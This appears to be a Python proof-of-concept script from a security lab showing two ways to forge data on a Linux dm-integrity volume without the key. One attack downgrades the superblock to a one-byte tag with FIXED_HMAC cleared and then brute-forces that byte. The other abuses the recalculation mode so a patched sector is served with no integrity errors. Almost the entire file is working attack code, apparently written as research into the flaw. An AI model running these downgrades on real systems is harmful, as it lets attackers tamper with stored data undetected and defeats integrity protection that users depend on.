#!/usr/bin/env python3
import os
import struct
import sys
import time

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "common"))
import lab

PATCH = b"HOST-WRITTEN: superblock downgrade, no integrity key"


def volume(name):
    image = os.path.join(os.environ.get("IMG_DIR", "/tmp"), "rip-i2-%s.img" % name)
    v = lab.Volume(image, "rip-i2-" + name, 64, journal_mac=True)
    v.teardown()
    v.format()
    v.attach()
    return v


def served(v):
    return lab.sudo("dd", "if=" + v.int_dev, "iflag=skip_bytes,count_bytes", "skip=0", "count=%d" % len(PATCH),
                    "status=none", capture_output=True).stdout


def tag_size_downgrade(v):
    sb = lab.read_superblock(v.image)
    old_tag, old_flags = struct.unpack_from("<H", sb, 10)[0], lab.superblock_flags(sb)
    struct.pack_into("<H", sb, 10, 1)
    struct.pack_into("<I", sb, 24, old_flags & ~lab.FIXED_HMAC)
    sb[28] = 3
    lab.write_bytes(v.image, 0, bytes(sb))
    geom = lab.layout(sb)
    lab.empty_journal(v.image, geom)
    data_offset, tag_offset = lab.locate(geom, 0)
    lab.write_bytes(v.image, data_offset, PATCH)
    v.open(journal=True)
    table = lab.output("dmsetup", "table", "--showkeys", v.name).strip()
    v.close()
    started = time.time()
    accepted = False
    for candidate in range(256):
        lab.write_bytes(v.image, tag_offset, bytes([candidate]))
        v.open(table=table)
        accepted = v.read(0)
        if accepted:
            break
        v.close()
    out = served(v) if accepted else b""
    v.close()
    print("i2: tag size %d -> 1 and FIXED_HMAC cleared; the victim opened the volume with its journal-MAC key" % old_tag)
    print("i2: the patched sector was accepted, tag byte 0x%02x found after %d re-activations in %.0fs, no key: %s"
          % (candidate, candidate + 1, time.time() - started, lab.yes_no(accepted and out == PATCH)))
    return accepted and out == PATCH


def recalculation_downgrade(v):
    v.open(journal=True)
    v.bypass([(0, 0, PATCH)], "recalc")
    out = served(v)
    mismatches = lab.output("dmsetup", "status", v.name).split()[3]
    v.close()
    print("i2: RECALCULATING set while suspended; on resume the patched sector was served, integrity errors %s, no key: %s"
          % (mismatches, lab.yes_no(out == PATCH)))
    return out == PATCH and mismatches == "0"


if __name__ == "__main__":
    ok = True
    for name, attack in (("tag-size", tag_size_downgrade), ("recalc", recalculation_downgrade)):
        v = volume(name)
        try:
            ok &= attack(v)
        finally:
            v.teardown()
    sys.exit(0 if ok else 1)
